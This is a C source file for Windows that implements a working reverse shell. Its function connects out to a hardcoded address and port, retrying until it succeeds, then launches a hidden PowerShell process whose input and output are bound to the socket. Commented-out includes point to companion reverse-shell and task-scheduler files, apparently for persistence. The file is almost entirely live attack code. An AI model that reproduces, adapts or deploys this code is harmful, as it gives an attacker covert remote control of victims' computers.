#define COBJMACROS
#include <winsock2.h>
#define COBJMACROS
#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>

// #include "reverse_shell.c"
// #include "task_scheduler.c"
WSADATA wsaData;
SOCKET Winsock;
struct sockaddr_in hax; 
char ip_addr[16] = "192.168.1.25"; 
char port[6] = "7777";            

STARTUPINFO si;
PROCESS_INFORMATION pi;


int startReverseShell(){
    WSAStartup(MAKEWORD(2, 2), &wsaData);
    Winsock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);

    struct hostent *host; 
    host = gethostbyname(ip_addr);
    strcpy_s(ip_addr, 16, inet_ntoa(*((struct in_addr *)host->h_addr)));

    hax.sin_family = AF_INET;
    hax.sin_port = htons(atoi(port));
    hax.sin_addr.s_addr = inet_addr(ip_addr);

    int connectSucceed = SOCKET_ERROR;
    while(connectSucceed == SOCKET_ERROR){
        Sleep(1000);
        connectSucceed = WSAConnect(Winsock, (SOCKADDR*)&hax, sizeof(hax), NULL, NULL, NULL, NULL);
    }

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW; 
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)Winsock;

    TCHAR ps[255] = TEXT("powershell.exe");
    
    WINBOOL processStarted = 0;
    while(processStarted == 0){
        Sleep(1000);
        processStarted = CreateProcessA(NULL, ps, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    }

    return EXIT_SUCCESS;
}